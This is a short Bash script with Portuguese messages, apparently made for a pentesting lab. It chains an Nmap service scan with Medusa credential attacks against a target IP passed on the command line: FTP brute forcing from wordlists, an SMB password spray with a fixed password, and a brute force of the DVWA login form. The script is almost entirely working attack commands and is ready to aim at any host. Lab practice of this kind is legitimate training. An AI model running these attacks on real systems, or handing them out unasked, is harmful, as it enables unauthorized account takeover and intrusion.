#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -lt 1 ]; then
  echo "Uso: $0 <IP_ALVO> [COOKIE_DVWA]"
  exit 1
fi

TARGET_IP="$1"
DVWA_COOKIE="${2:-}"
TIMESTAMP="$(date +%Y%m%d-%H%M%S)"
LOG_DIR="logs/${TIMESTAMP}"

mkdir -p "$LOG_DIR"

echo "[1/4] Descoberta de portas e serviços com Nmap em ${TARGET_IP}..."
nmap -sS -sV -p 21,80,139,445 "$TARGET_IP" -oN "${LOG_DIR}/nmap.txt"

echo "[2/4] Simulação FTP (-M ftp)..."
medusa -h "$TARGET_IP" \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M ftp -t 4 -O "${LOG_DIR}/ftp.log" || true

echo "[3/4] Password spraying SMB (-M smbnt)..."
medusa -h "$TARGET_IP" \
  -U wordlists/users.txt \
  -p "SenhaInicial2026" \
  -M smbnt -t 2 -O "${LOG_DIR}/smb-spray.log" || true

if [ -n "$DVWA_COOKIE" ]; then
  echo "[4/4] Teste em formulário web DVWA (-M http-form)..."
  medusa -h "$TARGET_IP" \
    -u admin \
    -P wordlists/passwords.txt \
    -M http-form \
    -m DIR:/dvwa/login.php \
    -m FORM:username \
    -m "FORM-DATA:username=admin&password=_PASS_&Login=Login" \
    -m "DENY-REGEXP:Login failed" \
    -c "Cookie: ${DVWA_COOKIE}" \
    -t 2 -O "${LOG_DIR}/dvwa.log" || true
else
  echo "[4/4] DVWA ignorado (passe o cookie de sessão como 2.º argumento se quiser testar)."
fi

echo "Concluído. Evidências guardadas em: ${LOG_DIR}"
